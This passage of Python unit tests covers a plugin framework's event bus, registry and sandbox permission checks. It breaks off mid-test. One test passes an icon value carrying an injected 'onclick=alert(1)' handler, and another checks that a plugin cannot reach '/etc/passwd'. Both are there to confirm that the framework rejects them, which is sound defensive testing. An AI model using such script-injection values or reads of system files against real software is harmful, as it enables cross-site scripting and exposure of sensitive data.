    def test_subscribe_and_publish_file_distribution_created(self):
        """订阅后发布文件分发创建事件应被收到。"""
        self.bus.subscribe('file_distribution.created', 'p1', self._handler)
        self.bus.publish_sync('file_distribution.created', {'task_uuid': 't1'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_file_download_success(self):
        """订阅后发布文件下载成功事件应被收到。"""
        self.bus.subscribe('file.download_success', 'p1', self._handler)
        self.bus.publish_sync('file.download_success', {'task_uuid': 't1', 'node_uuid': 'n1'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_file_download_failure(self):
        """订阅后发布文件下载失败事件应被收到。"""
        self.bus.subscribe('file.download_failure', 'p1', self._handler)
        self.bus.publish_sync('file.download_failure', {'task_uuid': 't1', 'error': 'timeout'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_user_login(self):
        """订阅后发布用户登录事件应被收到。"""
        self.bus.subscribe('user.login', 'p1', self._handler)
        self.bus.publish_sync('user.login', {'user_id': 1})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_user_logout(self):
        """订阅后发布用户登出事件应被收到。"""
        self.bus.subscribe('user.logout', 'p1', self._handler)
        self.bus.publish_sync('user.logout', {'user_id': 1})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_setting_changed(self):
        """订阅后发布设置变更事件应被收到。"""
        self.bus.subscribe('system.setting_changed', 'p1', self._handler)
        self.bus.publish_sync('system.setting_changed', {'key': 'base.website_name'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_plugin_loaded(self):
        """订阅后发布插件加载事件应被收到。"""
        self.bus.subscribe('system.plugin_loaded', 'p1', self._handler)
        self.bus.publish_sync('system.plugin_loaded', {'plugin_id': 'p2'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_plugin_unloaded(self):
        """订阅后发布插件卸载事件应被收到。"""
        self.bus.subscribe('system.plugin_unloaded', 'p1', self._handler)
        self.bus.publish_sync('system.plugin_unloaded', {'plugin_id': 'p2'})
        self.assertEqual(len(self.received), 1)

    def test_unsubscribe_removes_handler(self):
        """退订后处理器不应再被调用。"""
        self.bus.subscribe('node.online', 'p1', self._handler)
        self.bus.unsubscribe('node.online', 'p1')
        self.bus.publish_sync('node.online', {'uuid': 'n1'})
        self.assertEqual(len(self.received), 0)

    def test_unsubscribe_all_removes_all_handlers(self):
        """批量退订应移除插件全部处理器。"""
        self.bus.subscribe('node.online', 'p1', self._handler)
        self.bus.subscribe('node.offline', 'p1', self._handler)
        self.bus.subscribe('group.created', 'p1', self._handler)
        self.bus.unsubscribe_all('p1')
        self.bus.publish_sync('node.online', {})
        self.bus.publish_sync('node.offline', {})
        self.bus.publish_sync('group.created', {})
        self.assertEqual(len(self.received), 0)

    def test_multiple_plugins_same_event(self):
        """多个插件订阅同一事件应各自收到。"""
        received2 = []
        self.bus.subscribe('node.online', 'p1', self._handler)
        self.bus.subscribe('node.online', 'p2', lambda e: received2.append(e.data))
        self.bus.publish_sync('node.online', {'uuid': 'n1'})
        self.assertEqual(len(self.received), 1)
        self.assertEqual(len(received2), 1)

    def test_handler_exception_does_not_break_others(self):
        """单个处理器异常不应影响其他处理器。"""
        def bad_handler(event):
            """异常桩：直接抛出运行时错误。"""
            raise RuntimeError('boom')

        self.bus.subscribe('node.online', 'p1', bad_handler)
        self.bus.subscribe('node.online', 'p2', self._handler)
        self.bus.publish_sync('node.online', {'uuid': 'n1'})
        self.assertEqual(len(self.received), 1)

    def test_publish_no_subscribers(self):
        """无订阅者时发布不应报错。"""
        self.bus.publish_sync('nonexistent.event', {'data': 1})
        self.assertEqual(len(self.received), 0)

    def test_event_object_has_timestamp(self):
        """事件对象应携带时间戳。"""
        received_events = []
        self.bus.subscribe('node.online', 'p1', lambda e: received_events.append(e))
        self.bus.publish_sync('node.online', {'uuid': 'n1'})
        self.assertTrue(hasattr(received_events[0], 'timestamp'))
        self.assertGreater(received_events[0].timestamp, 0)

    def test_event_object_has_source_plugin(self):
        """事件对象应携带来源插件。"""
        received_events = []
        self.bus.subscribe('node.online', 'p1', lambda e: received_events.append(e))
        self.bus.publish_sync('node.online', {'uuid': 'n1'}, source_plugin='my-plugin')
        self.assertEqual(received_events[0].source_plugin, 'my-plugin')

    def test_is_valid_event_name_builtin(self):
        """内置事件名应全部合法。"""
        self.assertTrue(self.bus.is_valid_event_name('node.online'))
        self.assertTrue(self.bus.is_valid_event_name('group.created'))
        self.assertTrue(self.bus.is_valid_event_name('command.executed'))
        self.assertTrue(self.bus.is_valid_event_name('file.download_success'))
        self.assertTrue(self.bus.is_valid_event_name('file.download_failure'))

    def test_is_valid_event_name_custom(self):
        """自定义事件名应合法。"""
        self.assertTrue(self.bus.is_valid_event_name('myplugin:custom_event'))
        self.assertTrue(self.bus.is_valid_event_name('my.plugin.event'))

    def test_is_valid_event_name_invalid(self):
        """非法事件名应被拒绝。"""
        self.assertFalse(self.bus.is_valid_event_name('invalid'))
        self.assertFalse(self.bus.is_valid_event_name(''))
        self.assertFalse(self.bus.is_valid_event_name('no_separator'))

    def test_register_custom_event(self):
        """注册自定义事件后应出现在事件清单中。"""
        self.bus.register_custom_event('myplugin:custom')
        self.assertIn('myplugin:custom', self.bus.get_all_events())

    def test_register_custom_event_invalid_raises(self):
        """注册非法自定义事件应抛出 ValueError。"""
        with self.assertRaises(ValueError):
            self.bus.register_custom_event('invalid')

    def test_get_all_events_returns_sorted(self):
        """事件清单应按字典序返回。"""
        events = self.bus.get_all_events()
        self.assertEqual(events, sorted(events))

    def test_get_subscribers(self):
        """应能查询事件的订阅者。"""
        self.bus.subscribe('node.online', 'p1', self._handler)
        subs = self.bus.get_subscribers('node.online')
        self.assertEqual(len(subs), 1)
        self.assertEqual(subs[0]['plugin_id'], 'p1')

    def test_get_subscribers_empty(self):
        """无订阅者时应返回空列表。"""
        subs = self.bus.get_subscribers('nonexistent')
        self.assertEqual(subs, [])


class RegistryNodeActionTests(BaseTestCase):
    """测试 PluginRegistry 节点动作注册"""

    def setUp(self):
        """构造注册表实例。"""
        super().setUp()
        _reset_singletons()
        self.registry = PluginRegistry()

    def test_register_node_action(self):
        """注册节点 action 应可按完整名称查询。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'my_action', handler)
        action = self.registry.get_node_action('plugin:p1:my_action')
        self.assertIsNotNone(action)
        self.assertEqual(action['handler'], handler)
        self.assertEqual(action['original_name'], 'my_action')

    def test_register_node_action_with_signature(self):
        """声明签名的 action 应记录 needs_signature。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'secure_action', handler, needs_signature=True)
        action = self.registry.get_node_action('plugin:p1:secure_action')
        self.assertTrue(action['needs_signature'])

    def test_register_outbound_node_action_without_handler(self):
        """Panel 下发 action 只注册契约，不应伪造宿主处理器。"""
        self.registry.register_node_action(
            'p1',
            'prepare',
            None,
            needs_signature=True,
            direction='panel_to_node',
        )
        action = self.registry.get_node_action('plugin:p1:prepare')
        self.assertIsNone(action['handler'])
        self.assertEqual(action['direction'], 'panel_to_node')
        self.assertTrue(self.registry.plugin_action_needs_signature('plugin:p1:prepare'))

    def test_register_node_action_without_signature(self):
        """未声明签名的 action 默认不要求签名。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'normal_action', handler)
        action = self.registry.get_node_action('plugin:p1:normal_action')
        self.assertFalse(action['needs_signature'])

    def test_unregister_node_action(self):
        """注销节点 action 后应查询不到。"""
        handler = MagicMock()
        self.registry.register_node_action('p1', 'my_action', handler)
        self.registry.unregister_node_action('p1', 'my_action')
        action = self.registry.get_node_action('plugin:p1:my_action')
        self.assertIsNone(action)

    def test_get_all_node_actions(self):
        """应返回全部已注册节点 action。"""
        self.registry.register_node_action('p1', 'a1', MagicMock())
        self.registry.register_node_action('p1', 'a2', MagicMock())
        self.registry.register_node_action('p2', 'a3', MagicMock())
        all_actions = self.registry.get_all_node_actions()
        self.assertEqual(len(all_actions), 3)

    def test_get_node_action_not_found(self):
        """查询不存在的 action 应返回 None。"""
        action = self.registry.get_node_action('nonexistent')
        self.assertIsNone(action)

    def test_multiple_plugins_same_action_name(self):
        """不同插件的同名 action 应相互独立。"""
        self.registry.register_node_action('p1', 'my_action', MagicMock())
        self.registry.register_node_action('p2', 'my_action', MagicMock())
        a1 = self.registry.get_node_action('plugin:p1:my_action')
        a2 = self.registry.get_node_action('plugin:p2:my_action')
        self.assertIsNotNone(a1)
        self.assertIsNotNone(a2)
        self.assertIsNot(a1, a2)


class RegistryApiRouteTests(BaseTestCase):
    """测试 PluginRegistry API 路由注册"""

    def setUp(self):
        """构造注册表实例。"""
        super().setUp()
        _reset_singletons()
        self.registry = PluginRegistry()

    def test_register_api_route(self):
        """注册 API 路由应可按插件查询。"""
        handler = MagicMock()
        self.registry.register_api_route('p1', '/my-endpoint', handler)
        routes = self.registry.get_all_api_routes()
        self.assertIn('p1', routes)
        self.assertEqual(len(routes['p1']), 1)
        self.assertEqual(routes['p1'][0]['path'], 'my-endpoint')

    def test_register_api_route_with_methods(self):
        """显式 methods 应原样记录。"""
        handler = MagicMock()
        self.registry.register_api_route('p1', '/my-endpoint', handler, methods=['GET'])
        routes = self.registry.get_all_api_routes()
        self.assertEqual(routes['p1'][0]['methods'], ['GET'])

    def test_register_api_route_default_methods(self):
        """未指定 methods 时默认 GET 与 POST。"""
        handler = MagicMock()
        self.registry.register_api_route('p1', '/my-endpoint', handler)
        routes = self.registry.get_all_api_routes()
        self.assertEqual(routes['p1'][0]['methods'], ['GET', 'POST'])

    def test_register_multiple_routes(self):
        """多插件多路由应分别登记。"""
        self.registry.register_api_route('p1', '/a', MagicMock())
        self.registry.register_api_route('p1', '/b', MagicMock())
        self.registry.register_api_route('p2', '/c', MagicMock())
        routes = self.registry.get_all_api_routes()
        self.assertEqual(len(routes['p1']), 2)
        self.assertEqual(len(routes['p2']), 1)

    def test_register_api_route_allows_http_under_websocket_prefix(self):
        """HTTP 与 WebSocket 协议可安全共享插件 ws 子路径。"""
        self.registry.register_api_route('p1', '/ws/proxy/<path:rest>', MagicMock())
        routes = self.registry.get_all_api_routes()
        self.assertEqual(routes['p1'][0]['path'], 'ws/proxy/<path:rest>')

    def test_register_api_route_rejects_host_management_prefix(self):
        """插件仍不得覆盖宿主管理端点。"""
        with self.assertRaises(ValueError):
            self.registry.register_api_route('p1', '/frontend/assets', MagicMock())

    def test_get_all_api_routes_empty(self):
        """无路由时应返回空字典。"""
        routes = self.registry.get_all_api_routes()
        self.assertEqual(routes, {})


class RegistryFrontendComponentTests(BaseTestCase):
    """测试 PluginRegistry 前端组件注册"""

    def setUp(self):
        """构造注册表实例。"""
        super().setUp()
        _reset_singletons()
        self.registry = PluginRegistry()

    def test_register_frontend_component(self):
        """注册前端组件应完整记录菜单元数据。"""
        self.registry.register_frontend_component(
            'p1', 'MyPage', 'page', 'index.js',
            route_path='/my-page', menu_title='My Page', menu_icon='icon',
            menu_section='operations',
            menu_parent='sample-operations',
            menu_title_key='navigation.plugin.myPage',
            menu_parent_title='示例管理',
            menu_parent_title_key='navigation.plugin.sampleOperations',
            menu_parent_icon='mdi-rocket-launch',
            menu_parent_order=70,
        )
        components = self.registry.get_all_frontend_components()
        self.assertIn('p1', components)
        self.assertEqual(len(components['p1']), 1)
        self.assertEqual(components['p1'][0]['component_name'], 'MyPage')
        self.assertEqual(components['p1'][0]['component_type'], 'page')
        self.assertEqual(components['p1'][0]['menu_title'], 'My Page')
        self.assertEqual(components['p1'][0]['menu_section'], 'operations')
        self.assertEqual(components['p1'][0]['menu_parent'], 'sample-operations')
        self.assertEqual(components['p1'][0]['menu_title_key'], 'navigation.plugin.myPage')
        self.assertEqual(components['p1'][0]['menu_parent_title'], '示例管理')
        self.assertEqual(components['p1'][0]['menu_parent_title_key'], 'navigation.plugin.sampleOperations')
        self.assertEqual(components['p1'][0]['menu_parent_icon'], 'mdi-rocket-launch')
        self.assertEqual(components['p1'][0]['menu_parent_order'], 70)

    def test_register_frontend_component_with_assets(self):
        """组件应记录前端依赖与样式。"""
        self.registry.register_frontend_component(
            'p1', 'MyPage', 'page', 'index.vue',
            frontend_dependencies=['viewerjs'],
            styles=['page.css'],
        )
        component = self.registry.get_all_frontend_components()['p1'][0]
        self.assertEqual(component['frontend_dependencies'], ['viewerjs'])
        self.assertEqual(component['styles'], ['page.css'])
        self.assertEqual(component['scripts'], [])

    def test_register_frontend_component_rejects_extra_scripts(self):
        """宿主运行时禁止插件注入额外脚本资源，注册表必须拒绝该声明。"""
        with self.assertRaises(ValueError):
            self.registry.register_frontend_component(
                'p1', 'MyPage', 'page', 'index.vue',
                scripts=['page.js'],
            )

    def test_register_menu_item_without_entry(self):
        """menu_item 组件无需 entry 文件。"""
        self.registry.register_frontend_component(
            'p1', 'Menu', 'menu_item', '',
            route_path='/my-page', menu_title='My Page', menu_icon='icon'
        )
        components = self.registry.get_all_frontend_components()
        self.assertEqual(components['p1'][0]['component_type'], 'menu_item')
        self.assertEqual(components['p1'][0]['entry_file'], '')
        self.assertEqual(components['p1'][0]['route_path'], '/my-page')

    def test_register_multiple_components(self):
        """同一插件可注册多个组件。"""
        self.registry.register_frontend_component('p1', 'Page1', 'page', 'p1.js')
        self.registry.register_frontend_component('p1', 'Widget1', 'widget', 'w1.js')
        components = self.registry.get_all_frontend_components()
        self.assertEqual(len(components['p1']), 2)

    def test_unregister_plugin_removes_all(self):
        """卸载插件应清除全部前端、配置、action 与路由注册。"""
        self.registry.register_frontend_component('p1', 'Page1', 'page', 'p1.js')
        self.registry.register_config_entry('p1', 'Config', 'Config.vue')
        self.registry.register_node_action('p1', 'a1', MagicMock())
        self.registry.register_api_route('p1', '/test', MagicMock())
        self.registry.unregister_plugin('p1')
        self.assertEqual(self.registry.get_all_frontend_components(), {})
        self.assertEqual(self.registry.get_all_config_entries(), {})
        self.assertEqual(self.registry.get_all_node_actions(), {})
        self.assertEqual(self.registry.get_all_api_routes(), {})

    def test_get_frontend_components_for_menu(self):
        """菜单应按 menu_order 升序且仅含声明标题的组件。"""
        self.registry.register_frontend_component(
            'p1', 'Page1', 'page', 'p1.js', menu_title='Page 1', menu_order=2,
            menu_section='system',
            menu_title_key='navigation.plugin.page1',
        )
        self.registry.register_frontend_component(
            'p1', 'Page2', 'page', 'p2.js', menu_title='Page 2', menu_order=1,
            menu_section='system',
            menu_title_key='navigation.plugin.page2',
        )
        self.registry.register_frontend_component(
            'p1', 'Widget', 'widget', 'w.js'
        )
        with patch('src.apps.plugin.models.Plugin') as MockPlugin:
            MockPlugin.objects.filter.return_value.values_list.return_value = ['p1']
            menu = self.registry.get_frontend_components_for_menu()
        # Widget 未声明 menu_title，因此菜单只有 2 项
        self.assertEqual(len(menu), 2)
        # 按 menu_order 升序排列
        self.assertEqual(menu[0]['menu_title'], 'Page 2')
        self.assertEqual(menu[1]['menu_title'], 'Page 1')
        self.assertEqual(menu[1]['menu_section'], 'system')

    def test_get_frontend_components_for_menu_skips_missing_db_plugin(self):
        """数据库中不存在的插件应被跳过。"""
        self.registry.register_frontend_component(
            'p1', 'Page1', 'page', 'p1.js', menu_title='Page 1'
        )
        with patch('src.apps.plugin.models.Plugin') as MockPlugin:
            MockPlugin.objects.filter.return_value.values_list.return_value = []
            menu = self.registry.get_frontend_components_for_menu()
        self.assertEqual(menu, [])

    def test_get_config_entries_for_enabled_plugins(self):
        """配置入口应仅返回启用插件的条目。"""
        self.registry.register_config_entry('p1', 'Config', 'Config.vue', title='Config')
        self.registry.register_config_entry('p2', 'Config', 'Config.vue', title='Hidden')
        with patch('src.apps.plugin.models.Plugin') as MockPlugin:
            MockPlugin.objects.filter.return_value.values_list.return_value = ['p1']
            entries = self.registry.get_config_entries_for_enabled_plugins()
        self.assertEqual(len(entries), 1)
        self.assertEqual(entries[0]['plugin_id'], 'p1')

    def test_register_dashboard_component(self):
        """仪表盘组件应记录尺寸约束。"""
        self.registry.register_frontend_component(
            'p1',
            'Dashboard',
            'dashboard',
            'Dashboard.vue',
            title='Overview',
            icon='mdi-view-dashboard-outline',
            dashboard={
                'default_size': 'small',
                'allowed_sizes': ['small', 'large'],
                'order': 3,
            },
        )

        components = self.registry.get_all_frontend_components()['p1']
        self.assertEqual(components[0]['component_type'], 'dashboard')
        self.assertEqual(components[0]['dashboard']['default_size'], 'small')
        self.assertEqual(components[0]['dashboard']['allowed_sizes'], ['small', 'large'])

    def test_register_dashboard_module_success(self):
        """仪表盘模块注册应生成布局约束。"""
        self.create_plugin(name='p1', status='enabled')
        self.registry.register_dashboard_module(
            'p1',
            'plugin.p1.capacity',
            'CapacityWidget',
            'CapacityWidget.vue',
            title='容量视图',
            color='info',
            dashboard={
                'minW': 2,
                'minH': 2,
                'maxW': 8,
                'maxH': 6,
                'defaultW': 4,
                'defaultH': 3,
                'displayModes': [{'mode': 'card', 'label': '卡片', 'icon': 'mdi-card-text-outline'}],
            },
        )

        modules = self.registry.get_dashboard_modules()

        self.assertEqual(len(modules), 1)
        self.assertEqual(modules[0]['moduleType'], 'plugin.p1.capacity')
        self.assertEqual(modules[0]['layoutConstraints']['defaultW'], 4)

    def test_register_dashboard_module_duplicate_module_type_fails(self):
        """重复 moduleType 应被拒绝。"""
        self.registry.register_dashboard_module(
            'p1',
            'plugin.shared.module',
            'First',
            'First.vue',
        )

        with self.assertRaises(ValueError):
            self.registry.register_dashboard_module(
                'p2',
                'plugin.shared.module',
                'Second',
                'Second.vue',
            )

    def test_register_dashboard_module_invalid_metadata_fails(self):
        """非法颜色与显示模式应被拒绝。"""
        with self.assertRaises(ValueError):
            self.registry.register_dashboard_module(
                'p1',
                'plugin.bad.color',
                'BadWidget',
                'BadWidget.vue',
                color='hotpink',
            )

        with self.assertRaises(ValueError):
            self.registry.register_dashboard_module(
                'p1',
                'plugin.bad.mode',
                'BadWidget',
                'BadWidget.vue',
                dashboard={'displayModes': [{'mode': 'raw_json', 'label': 'Raw'}]},
            )

    def test_register_dashboard_module_accepts_safe_mdi_plugin_icons(self):
        """安全的 mdi 图标应被接受。"""
        self.create_plugin(name='p1', status='enabled')
        self.registry.register_frontend_component(
            'p1',
            'PatrolDashboardWidget',
            'dashboard',
            'PatrolDashboardWidget.vue',
            title='设备巡检',
            icon='mdi-shield-check-outline',
            dashboard={'moduleType': 'plugin.p1.summary'},
        )
        self.registry.register_frontend_component(
            'p1',
            'DutyDashboardWidget',
            'dashboard',
            'DutyDashboardWidget.vue',
            title='今日值班',
            icon='mdi-calendar-check-outline',
            dashboard={'moduleType': 'plugin.p1.today'},
        )

        modules = self.registry.get_dashboard_modules()

        self.assertEqual(
            [item['icon'] for item in modules],
            ['mdi-shield-check-outline', 'mdi-calendar-check-outline'],
        )

    def test_register_dashboard_module_rejects_unsafe_icon_value(self):
        """含脚本的图标值应被拒绝。"""
        with self.assertRaises(ValueError):
            self.registry.register_dashboard_module(
                'p1',
                'plugin.bad.icon',
                'BadWidget',
                'BadWidget.vue',
                icon='mdi-view-dashboard-outline onclick=alert(1)',
            )

    def test_dashboard_frontend_component_is_registered_as_module(self):
        """仪表盘前端组件应自动注册为模块。"""
        self.create_plugin(name='p1', status='enabled')
        self.registry.register_frontend_component(
            'p1',
            'HealthWidget',
            'dashboard',
            'HealthWidget.vue',
            title='健康视图',
            dashboard={'moduleType': 'plugin.p1.health', 'defaultW': 5, 'defaultH': 3},
        )

        modules = self.registry.get_dashboard_modules()

        self.assertEqual(modules[0]['moduleType'], 'plugin.p1.health')
        self.assertEqual(modules[0]['component_name'], 'HealthWidget')
        self.assertEqual(modules[0]['layoutConstraints']['defaultW'], 5)

    def test_get_dashboard_modules_for_enabled_plugins_skips_disabled_plugins(self):
        """禁用插件的仪表盘模块应被跳过。"""
        self.create_plugin(name='p1', status='enabled', manifest={'name': 'Enabled Plugin'})
        self.create_plugin(name='p2', status='disabled', manifest={'name': 'Disabled Plugin'})
        self.registry.register_frontend_component(
            'p1', 'EnabledDashboard', 'dashboard', 'EnabledDashboard.vue', title='Enabled'
        )
        self.registry.register_frontend_component(
            'p2', 'DisabledDashboard', 'dashboard', 'DisabledDashboard.vue', title='Disabled'
        )

        modules = self.registry.get_dashboard_modules_for_enabled_plugins()

        self.assertEqual([item['module_id'] for item in modules], ['p1:EnabledDashboard'])


class RegistryScreenHookTests(BaseTestCase):
    """测试 PluginRegistry 大屏 Hook 注册"""

    def setUp(self):
        """构造注册表实例。"""
        super().setUp()
        _reset_singletons()
        self.registry = PluginRegistry()

    @patch('src.apps.screen.hooks.registry.ScreenHookRegistry')
    def test_register_screen_hook(self, MockRegistry):
        """注册大屏 Hook 应委托给 ScreenHookRegistry。"""
        mock_instance = MagicMock()
        MockRegistry.return_value = mock_instance
        self.registry.register_screen_hook('p1', 'transform_data', {'priority': 1})
        mock_instance.register_hook.assert_called_once_with('p1', 'transform_data', {'priority': 1})

    @patch('src.apps.screen.hooks.registry.ScreenHookRegistry')
    def test_unregister_screen_hooks(self, MockRegistry):
        """卸载插件应注销其大屏 Hook。"""
        mock_instance = MagicMock()
        MockRegistry.return_value = mock_instance
        self.registry.unregister_plugin_screen_hooks('p1')
        mock_instance.unregister_plugin.assert_called_once_with('p1')


class PluginContextPermissionTests(BaseTestCase):
    """测试 PluginContext.has_permission 各种场景"""

    def setUp(self):
        """构造事件总线与注册表。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()

    def _ctx(self, permissions, sandbox_disabled=False, plugin_dir='/tmp/test'):
        """构造指定权限的插件上下文。"""
        return PluginContext(
            plugin_id='test', event_bus=self.bus, registry=self.registry,
            permissions=permissions, plugin_dir=plugin_dir,
            sandbox_disabled=sandbox_disabled,
        )

    def test_wildcard_permission(self):
        """* 通配应放行普通权限但拒绝作用域插件权限。"""
        ctx = self._ctx(['*'])
        self.assertTrue(ctx.has_permission('anything'))
        self.assertTrue(ctx.has_permission('node.info'))
        self.assertTrue(ctx.has_permission('file.read'))
        self.assertFalse(ctx.has_permission('plugin.hook:provider-registry.verify'))

    def test_exact_permission(self):
        """精确权限应命中且不越界。"""
        ctx = self._ctx(['node.info', 'node.command'])
        self.assertTrue(ctx.has_permission('node.info'))
        self.assertTrue(ctx.has_permission('node.command'))
        self.assertFalse(ctx.has_permission('file.read'))

    def test_prefix_wildcard_permission(self):
        """node.* 前缀通配应命中 node 权限。"""
        ctx = self._ctx(['node.*'])
        self.assertTrue(ctx.has_permission('node.info'))
        self.assertTrue(ctx.has_permission('node.command'))
        self.assertFalse(ctx.has_permission('file.read'))

    def test_scoped_plugin_wildcard_permission(self):
        """作用域通配应只匹配指定插件。"""
        ctx = self._ctx(['plugin.hook', 'plugin.hook:captcha-*.verify'])
        self.assertTrue(ctx.has_permission('plugin.hook:captcha-traditional.verify'))
        self.assertTrue(ctx.has_permission('plugin.hook:captcha-turnstile.verify'))
        self.assertFalse(ctx.has_permission('plugin.hook:oauth2-github.verify'))

    def test_file_path_permission_exact(self):
        """文件路径前缀权限应精确匹配。"""
        ctx = self._ctx(['file.path:/data/plugins/myplugin'])
        self.assertTrue(ctx.has_permission('file.path:/data/plugins/myplugin/config.json'))
        self.assertFalse(ctx.has_permission('file.path:/etc/passwd'))

    def test_file_path_permission_wildcard(self):
        """file.path 通配应放行任意路径。"""
        ctx = self._ctx(['file.path'])
        self.assertTrue(ctx.has_permission('file.path:/any/path'))

    def test_no_permissions(self):
        """无权限时全部拒绝。"""
        ctx = self._ctx([])
        self.assertFalse(ctx.has_permission('node.info'))
        self.assertFalse(ctx.has_permission('anything'))

    def test_has_network_access(self):
        """声明 network.access 应允许网络访问。"""
        ctx = self._ctx(['network.access'])
        self.assertTrue(ctx.has_network_access())

    def test_has_network_access_sandbox_disabled(self):
        """沙箱关闭时无需声明即允许网络访问。"""
        ctx = self._ctx([], sandbox_disabled=True)
        self.assertTrue(ctx.has_network_access())

    def test_no_network_access(self):
        """未声明时不应允许网络访问。"""
        ctx = self._ctx([])
        self.assertFalse(ctx.has_network_access())

    def test_has_package_install(self):
        """声明 package.install 应允许安装。"""
        ctx = self._ctx(['package.install'])
        self.assertTrue(ctx.has_package_install())

    def test_has_package_manage(self):
        """package.manage 应同时允许安装。"""
        ctx = self._ctx(['package.manage'])
        self.assertTrue(ctx.has_package_install())

    def test_no_package_install(self):
        """未声明时不应允许安装。"""
        ctx = self._ctx([])
        self.assertFalse(ctx.has_package_install())

    def test_get_allowed_file_paths(self):
        """应返回去重后的授权路径。"""
        ctx = self._ctx(['file.path:/data/a', 'file.path:/data/b', 'node.info'])
        paths = ctx.get_allowed_file_paths()
        self.assertEqual(set(paths), {'/data/a', '/data/b'})

    def test_get_allowed_file_paths_empty(self):
        """未授权文件路径时应返回空列表。"""
        ctx = self._ctx(['node.info'])
        paths = ctx.get_allowed_file_paths()
        self.assertEqual(paths, [])

    def test_get_plugin_data_dir(self):
        """插件数据目录应自动创建。"""
        import tempfile
        with tempfile.TemporaryDirectory() as tmpdir:
            ctx = self._ctx([], plugin_dir=tmpdir)
            with self.settings(DATA_DIR=tmpdir):
                result = ctx.get_plugin_data_dir()
            self.assertEqual(result, os.path.join(tmpdir, 'plugin-data', 'test'))
            self.assertTrue(os.path.exists(result))


class BasePluginPermissionTests(BaseTestCase):
    """测试 BasePlugin 便利方法的权限检查"""

    def setUp(self):
        """构造事件总线与注册表。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()

    def _make_plugin(self, permissions, capability_set=None):
        """构造指定权限的插件实例。"""
        ctx = PluginContext(
            plugin_id='test', event_bus=self.bus, registry=self.registry,
            permissions=permissions, plugin_dir='/tmp/test',
            capability_set=capability_set,
        )
        plugin = ConcretePlugin()
        plugin.plugin_id = 'test'
        plugin.set_context(ctx)
        return plugin

    def test_get_nodes_requires_node_info(self):
        """无 node.info 权限时 get_nodes 应抛 PermissionError。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.get_nodes()

    def test_get_nodes_with_permission(self):
        """有 node.info 权限时 get_nodes 应正常返回。"""
        plugin = self._make_plugin(['node.info'])
        with patch('src.apps.node_manager.models.Node') as MockNode:
            MockNode.objects.all.return_value.select_related.return_value = []
            result = plugin.get_nodes()
            self.assertEqual(result, [])

    def test_get_node_requires_node_info(self):
        """无 node.info 权限时 get_node 应抛 PermissionError。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.get_node('uuid')

    def test_get_setting_requires_setting_read(self):
        """无 setting.read 权限时读取设置应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.get_setting('enabled')

    def test_set_setting_requires_setting_write(self):
        """无 setting.write 权限时写入设置应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.set_setting('enabled', True)

    def test_register_setting_requires_setting_define(self):
        """无 setting.define 权限时注册设置应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.register_setting('enabled', default=True, label='启用')

    def test_register_permission_requires_permission_define(self):
        """无 permission.define 权限时注册权限应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.register_permission('view', '查看插件')

    def test_register_audit_action_requires_audit_define(self):
        """无 audit.define 权限时注册审计 action 应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.register_audit_action('同步数据')

    def test_write_audit_requires_audit_write(self):
        """无 audit.write 权限时写审计应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.write_audit(self.admin_user, '同步数据')

    def test_http_get_requires_network_access(self):
        """无 network.access 权限时 http_get 应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.http_get('http://example.com')

    def test_http_post_requires_network_access(self):
        """无 network.access 权限时 http_post 应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.http_post('http://example.com')

    def test_http_get_uses_declared_network_egress(self):
        """http_get 应使用声明的出口策略。"""
        from src.apps.plugin.core.capabilities import NetworkEgressGrant, RuntimeCapabilitySet

        capability_set = RuntimeCapabilitySet(
            plugin_id='test',
            permissions=frozenset({'network.access'}),
            network_egress=(
                NetworkEgressGrant(
                    name='webhook',
                    schemes=('https',),
                    hosts=('example.com',),
                    methods=('GET',),
                ),
            ),
        )
        plugin = self._make_plugin(['network.access'], capability_set=capability_set)

        with patch('src.apps.plugin.core.port_adapters.NetworkPortAdapter') as adapter_class:
            adapter_class.return_value.get.return_value = {'ok': True}
            result = plugin.http_get('https://example.com/hook', egress='webhook')

        self.assertEqual(result, {'ok': True})
        egress_definition = adapter_class.call_args.kwargs['egress_definition']
        self.assertEqual(egress_definition.name, 'webhook')

    def test_http_get_rejects_unknown_network_egress(self):
        """未知出口策略应被拒绝。"""
        from src.apps.plugin.core.capabilities import RuntimeCapabilitySet

        capability_set = RuntimeCapabilitySet(
            plugin_id='test',
            permissions=frozenset({'network.access'}),
            network_egress=(),
        )
        plugin = self._make_plugin(['network.access'], capability_set=capability_set)

        with self.assertRaises(PermissionError):
            plugin.http_get('https://example.com/hook', egress='missing')

    def test_read_file_requires_file_read(self):
        """无 file.read 权限时读文件应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.read_file('test.txt')

    def test_read_file_rejects_write_mode(self):
        """读权限不允许写模式。"""
        plugin = self._make_plugin(['file.read'])
        with self.assertRaises(PermissionError):
            plugin.read_file('test.txt', mode='w')

    def test_write_file_requires_file_write(self):
        """无 file.write 权限时写文件应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.write_file('test.txt', 'content')

    def test_write_file_rejects_read_mode(self):
